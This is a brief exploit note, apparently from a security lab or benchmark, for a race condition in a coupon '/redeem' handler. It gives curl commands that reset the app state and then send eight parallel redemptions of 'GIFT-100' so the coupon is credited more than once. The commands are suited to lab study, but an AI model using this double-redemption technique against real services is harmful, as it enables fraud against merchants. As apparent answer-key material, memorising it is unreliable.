# Vulnerability: race_condition
# Sink: app.js (/redeem handler, check-then-update flow across SELECT + delayed UPDATEs)

## Tier 1 — Quick Commands
```bash
curl "TARGET_URL/api/coupon"
curl -s -X POST "TARGET_URL/api/reset" -H 'Content-Type: application/json' -d '{}'
for i in $(seq 1 8); do curl -s -X POST "TARGET_URL/redeem" -H 'Content-Type: application/json' -d '{"code":"GIFT-100"}' & done; wait
curl "TARGET_URL/api/me"
```